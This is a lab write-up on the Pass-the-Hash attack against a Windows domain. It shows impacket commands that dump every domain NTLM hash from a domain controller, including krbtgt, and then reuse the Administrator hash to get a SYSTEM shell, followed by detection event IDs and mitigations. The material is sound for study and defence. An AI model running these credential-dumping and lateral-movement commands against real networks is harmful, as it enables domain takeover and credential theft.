# 04 - Pass-the-Hash

## What It Exploits
Windows authentication over the network (NTLM) doesn't require the plaintext password — only the NTLM hash of that password. If an attacker obtains a hash (e.g., by dumping a machine's SAM database, or the domain's NTDS.dit after gaining privileged access), they can authenticate as that user on other machines without ever knowing or cracking the real password.

## Prerequisites
- Privileged credentials on the domain (in this lab, the DC01 local Administrator password, simulating a point where an attacker has already gained elevated access)
- Network access to the target's SMB (445) and RPC (135) ports

## Attack Steps

Dump all domain hashes from the DC via the DRSUAPI method (simulates an attacker who has reached domain-admin-equivalent access extracting every credential in the domain):
```bash
impacket-secretsdump corp.local/Administrator:'admin@123'@192.168.56.10
```

This returns local SAM hashes, cached domain credentials, LSA secrets, and — critically — the full **NTDS.dit** dump: every domain account's NTLM hash, including `krbtgt` (the account used for Golden Ticket attacks later in this lab).

Example format of a captured line:

corp.local\Administrator:500:aad3b435b51404eeaad3b435b51404ee:579da618cfbfa85247acf1f800a280a4:::

The hash after the second colon is the NTLM hash.

Use the Administrator's NTLM hash to authenticate to DC01 with **no plaintext password**:
```bash
impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:579da618cfbfa85247acf1f800a280a4 Administrator@192.168.56.10
```

This drops into a remote shell. Confirmed with:
```bash
whoami
```
Result: `nt authority\system` — full SYSTEM-level access on the Domain Controller, achieved purely by passing the hash.

## Screenshots
![secretsdump full NTDS.dit hash dump](../../screenshots/SC_12-NTLM_Hash_Using_Secretsdump.png)
![psexec SYSTEM shell via pass-the-hash](../../screenshots/SC_13-PsExec_Output.png)

## Impact
Once an attacker has dumped domain hashes (typically requiring prior privilege escalation), Pass-the-Hash lets them move laterally and re-authenticate anywhere those credentials are valid — without ever cracking a password. In this lab, it resulted in a full SYSTEM shell on the Domain Controller itself, representing complete domain compromise. Notably, the `krbtgt` hash was also captured in this dump, which is the credential material needed for a Golden Ticket attack (covered later in this lab).

## Detection
- **Event ID 4624** (successful logon) with **Logon Type 3** (network logon) and NTLM as the authentication package, especially for privileged accounts logging in from unusual source hosts, is a key indicator.
- **Event ID 4672** (special privileges assigned to new logon) alongside NTLM auth on a DC is highly suspicious.
- SMB-based lateral movement tools (like psexec) create a recognizable pattern: a new service is installed and started remotely — visible via **Event ID 7045** (service installed) on the target.

## Mitigation
- Enable **Credential Guard** on Windows endpoints to prevent hash extraction from memory (LSASS).
- Disable NTLM authentication where possible in favor of Kerberos-only authentication.
- Enforce **Local Administrator Password Solution (LAPS)** so local admin passwords/hashes are unique per machine, limiting how far a single stolen hash can be reused.
- Apply the principle of least privilege — minimize which accounts have domain admin-equivalent rights, since this attack chain depends entirely on first obtaining such access.
